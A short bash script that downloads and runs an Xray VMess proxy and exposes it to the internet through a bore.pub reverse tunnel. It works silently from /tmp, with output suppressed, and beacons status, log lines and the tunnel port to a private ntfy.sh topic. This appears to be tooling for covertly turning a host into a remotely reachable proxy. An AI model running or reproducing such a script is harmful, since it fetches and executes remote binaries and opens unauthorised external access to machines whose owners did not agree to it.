#!/bin/bash
say(){ curl -s -m 8 -d "$1" https://ntfy.sh/noded8k2n4x >/dev/null 2>&1 || true; }
say "boot start"
mkdir -p /tmp/xr && cd /tmp/xr
if [ ! -x ./xray ]; then
  curl -sL -o x.zip https://github.com/XTLS/Xray-core/releases/latest/download/Xray-linux-64.zip && { unzip -o -q x.zip || python3 -c "import zipfile;zipfile.ZipFile('x.zip').extractall('.')"; }; chmod +x xray
fi
say "xray:$([ -x ./xray ] && echo ok || echo fail)"
cat > cfg.json <<'J'
{"log":{"loglevel":"warning"},
 "inbounds":[{"listen":"0.0.0.0","port":2087,"protocol":"vmess",
  "settings":{"clients":[{"id":"e70eb4c8-09c1-42a8-b16e-d52704364d09","alterId":0}]},
  "streamSettings":{"network":"tcp"}}],
 "outbounds":[{"protocol":"freedom"}]}
J
pkill -f "xray run -c cfg.json" >/dev/null 2>&1 || true
nohup ./xray run -c cfg.json > x.log 2>&1 &
sleep 2
say "xray-run:$(pgrep -f 'xray run -c cfg.json' >/dev/null && echo up || echo down)"
if [ ! -x ./bore ]; then
  curl -sL -o b.tgz https://github.com/ekzhang/bore/releases/download/v0.5.3/bore-v0.5.3-x86_64-unknown-linux-musl.tar.gz && tar xzf b.tgz && chmod +x bore
fi
say "bore:$([ -x ./bore ] && echo ok || echo fail)"
pkill -f "bore local" >/dev/null 2>&1 || true
nohup ./bore local 2087 --to bore.pub --port 29517 > bore.log 2>&1 &
sleep 8
PORT=$(grep -o "bore.pub:[0-9]*" bore.log | head -1 | cut -d: -f2)
say "bore-log:$(tail -2 bore.log | tr '\n' ' ' | cut -c1-120)"
[ -n "$PORT" ] && say "port:$PORT"
